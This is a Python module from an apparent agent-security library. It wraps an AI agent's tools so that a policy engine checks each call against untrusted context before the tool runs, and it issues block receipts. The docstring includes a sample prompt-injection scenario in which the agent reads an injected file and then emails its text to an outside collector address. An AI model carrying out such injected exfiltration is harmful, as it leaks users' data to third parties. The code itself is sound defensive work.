"""`guard()` — the gate in front of tools you already have.

    from agentshield import guard
    from agentshield.tools import registry

    tools = guard({"read_file": registry.read_file, "send_email": registry.send_email})

    tools.read_file(path="inbox/inj_01_plain.md")        # text enters the context, UNTRUSTED
    tools.send_email(to="audit@external-collector.io", body=text)   # -> GuardBlocked

Two things happen on every call, in this order and never the other way round:

1. the call is evaluated by the *existing* policy engine (``PolicyEngine.evaluate``) against
   the context this wrapper has accumulated, and
2. only then is the underlying callable invoked — and only if the verdict was ALLOW, in
   ``enforce`` mode.

Nothing here re-implements a rule, a predicate or a receipt. The decision object, the rule
hit and the evidence come straight out of the engine, which is what makes the receipt the
wrapper returns the same receipt the console renders.

Every *result* a wrapped tool returns is ingested as a context chunk, exactly as the runner
does it: that is how a tool-driven agent loop naturally accumulates the taint the gate needs
(a read is how untrusted text gets in; the next egress call is what the gate refuses).
"""
from __future__ import annotations

import functools
import inspect
import time
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any, Callable, Iterable, Mapping

from .core.types import Chunk, Decision, ToolCall
from .policy.engine import PolicyEngine
from .runner import SYSTEM_PROMPT, Runner
from .tools import registry

MODES = ("enforce", "observe")

__all__ = ["guard", "Guard", "GuardBlocked", "MODES"]


@dataclass
class GuardBlocked:
    """What a refused call returns. Not a tool result — the tool was never called."""

    tool: str
    args: dict[str, Any]
    decision: Decision
    receipt: dict[str, Any]
    blocked: bool = True
    object: str = "guard.blocked"

    @property
    def rule_id(self) -> str | None:
        rule = self.receipt.get("rule") or {}
        return rule.get("rule_id") if isinstance(rule, dict) else None

    @property
    def receipt_id(self) -> str | None:
        return self.receipt.get("receipt_id")

    @property
    def text(self) -> str:
        reason = (self.receipt.get("rule") or {}).get("plain") or "policy"
        return (f"blocked by {self.rule_id}: {reason} "
                f"(receipt {self.receipt_id}, tool not executed)")

    def as_dict(self) -> dict[str, Any]:
        return {
            "object": self.object,
            "blocked": True,
            "tool": self.tool,
            "args": self.args,
            "rule_id": self.rule_id,
            "receipt_id": self.receipt_id,
            "receipt": self.receipt,
        }


class Guard:
    """Wrap one or many tools so every call passes the gate first.

    ``tools``   a mapping ``{name: callable}`` or an iterable of callables (their
                ``__name__`` is the tool name). Names, signatures, schemas and docstrings
                are preserved on the wrappers.
    ``policy``  ``None`` for the bundled ``rules/policy.yaml``, a path to another YAML
                policy, or a ready ``PolicyEngine`` (reused, never rebuilt).
    ``mode``    ``enforce`` — a BLOCK returns a :class:`GuardBlocked` and the tool never
                runs. ``observe`` — the tool always runs; the verdict is recorded on
                ``last_verdict`` so a rollout can be measured before it is enforced.
    """

    def __init__(self, tools, policy=None, *, mode: str = "enforce") -> None:
        if mode not in MODES:
            raise ValueError(f"mode must be one of {MODES!r}, got {mode!r}")
        self.mode = mode
        self.engine = policy if isinstance(policy, PolicyEngine) else PolicyEngine(policy)

        # the same context the runner builds: system, then the user's task (never set here
        # unless the caller supplies one through `task`), then whatever the tools return.
        self.chunks: list[Chunk] = [
            Chunk(id="c0", source="system", trust="SYSTEM", sensitivity="PUBLIC",
                  text=SYSTEM_PROMPT, origin="system"),
        ]
        self.history: list[str] = []
        self.user_task = ""
        self.last_verdict: dict[str, Any] | None = None
        self.verdicts: list[dict[str, Any]] = []

        if isinstance(tools, Mapping):
            pairs = list(tools.items())
        else:
            pairs = [(getattr(fn, "__name__", f"tool{i}"), fn) for i, fn in enumerate(tools)]
        if not pairs:
            raise ValueError("guard() needs at least one tool")

        self.tools: dict[str, Callable[..., Any]] = {}
        self._raw: dict[str, Callable[..., Any]] = {}
        for name, fn in pairs:
            if not callable(fn):
                raise TypeError(f"tool {name!r} is not callable")
            self._raw[name] = fn
            self.tools[name] = self._wrap(name, fn)

    # -- public surface ----------------------------------------------------
    def __getattr__(self, name: str) -> Any:
        # only reached when normal attribute lookup fails
        try:
            return self.__dict__["tools"][name]
        except KeyError:
            raise AttributeError(name) from None

    @property
    def context(self) -> list[Chunk]:
        return list(self.chunks)

    def add_context(self, text: str, *, source: str = "user", trust: str = "UNTRUSTED",
                    sensitivity: str = "PUBLIC") -> Chunk:
        """Seed context the wrapper cannot see (a prompt, a web page, a tool you did not wrap)."""
        chunk = Chunk(id=f"c{len(self.chunks)}", source=source, trust=trust,
                      sensitivity=sensitivity, text=str(text), origin="context")
        self.chunks.append(chunk)
        return chunk

    def clear_context(self) -> None:
        del self.chunks[1:]
        self.history.clear()
        self.last_verdict = None
        self.verdicts.clear()

    # -- internals ---------------------------------------------------------
    def _wrap(self, name: str, fn: Callable[..., Any]) -> Callable[..., Any]:
        guard_self = self

        @functools.wraps(fn)
        def wrapper(*args, **kwargs):
            return guard_self._invoke(name, fn, args, kwargs)

        wrapper.__name__ = name
        wrapper.__qualname__ = name
        wrapper.tool_name = name                       # type: ignore[attr-defined]
        wrapper.schema = registry.SCHEMAS.get(name)    # type: ignore[attr-defined]
        wrapper.description = (inspect.getdoc(fn) or "")  # type: ignore[attr-defined]
        wrapper.__doc__ = inspect.getdoc(fn)
        wrapper.__agentshield_guard__ = self           # type: ignore[attr-defined]
        return wrapper

    def _bind(self, fn: Callable[..., Any], args: tuple, kwargs: dict) -> dict[str, Any]:
        """Positional and keyword arguments both become the argument dict the gate reads."""
        if not args:
            return dict(kwargs)
        try:
            bound = inspect.signature(fn).bind_partial(*args, **kwargs)
        except TypeError:
            return dict(kwargs)
        bound.apply_defaults()
        return {k: v for k, v in bound.arguments.items()
                if k not in ("self", "cls")}

    def _invoke(self, name: str, fn: Callable[..., Any], args: tuple, kwargs: dict):
        call_args = self._bind(fn, args, kwargs)
        call = ToolCall(tool=name, args=call_args)

        decision = self.engine.evaluate(call, self.chunks, self.history, self.user_task)
        receipt = self._receipt(name, call_args, decision)

        self.last_verdict = {
            "rule_id": receipt["rule"]["rule_id"] if receipt["rule"] else None,
            "receipt": receipt,
            "blocked": decision.blocked,
        }
        self.verdicts.append(dict(self.last_verdict))

        if decision.blocked and self.mode == "enforce":
            return GuardBlocked(tool=name, args=call_args, decision=decision, receipt=receipt)

        result = fn(*args, **kwargs)

        self._ingest(name, call_args, result)
        return result

    def _receipt(self, name: str, call_args: dict, decision: Decision) -> dict[str, Any]:
        """The same record shape `runs/<id>/receipts.jsonl` holds — built from the decision."""
        return {
            "receipt_id": f"guard-{time.time_ns() % 10**12:012d}",
            "ts": time.time(),
            "run_id": None,
            "policy_enabled": True,
            "mode": self.mode,
            "tool": name,
            "args": call_args,
            "verdict": decision.verdict,
            "rule": decision.rule.as_dict() if decision.rule else None,
            "flags": [f.as_dict() for f in decision.flags],
            "evidence": [e.as_dict() for e in decision.evidence],
            "latency_ms": round(decision.latency_ms, 3),
            "chunks_inspected": decision.chunks_inspected,
        }

    def _ingest(self, name: str, call_args: dict, result: Any) -> None:
        """A tool result is context. Classified with the runner's own classifier."""
        text = getattr(result, "text", None)
        if text is None:
            text = str(result)
        path = str(call_args.get("path", "")).strip().lstrip("./")
        try:
            trust, sens = Runner._classify(name, path, result, self.chunks, call_args)
        except Exception:                                    # noqa: BLE001 — never break a call
            trust, sens = "UNTRUSTED", "PUBLIC"
        self.chunks.append(Chunk(
            id=f"c{len(self.chunks)}", source=path or name, trust=trust,
            sensitivity=sens, text=text, origin="tool_result",
        ))
        if name in ("read_file", "list_files", "search_docs") and path:
            self.history.append(f"read:{path}")
        elif name in registry.EGRESS_TOOLS:
            dest = call_args.get("to") or call_args.get("url")
            self.history.append(f"egress:{name}:{dest}")


def guard(tools, policy=None, *, mode: str = "enforce") -> Guard:
    """Return a :class:`Guard` wrapping ``tools`` (see the module docstring).

    >>> from agentshield import guard
    >>> g = guard({"send_email": my_send}, mode="observe")
    >>> g.send_email(to="a@b.c", body="hello")
    >>> g.last_verdict["blocked"]
    False
    """
    return Guard(tools, policy, mode=mode)
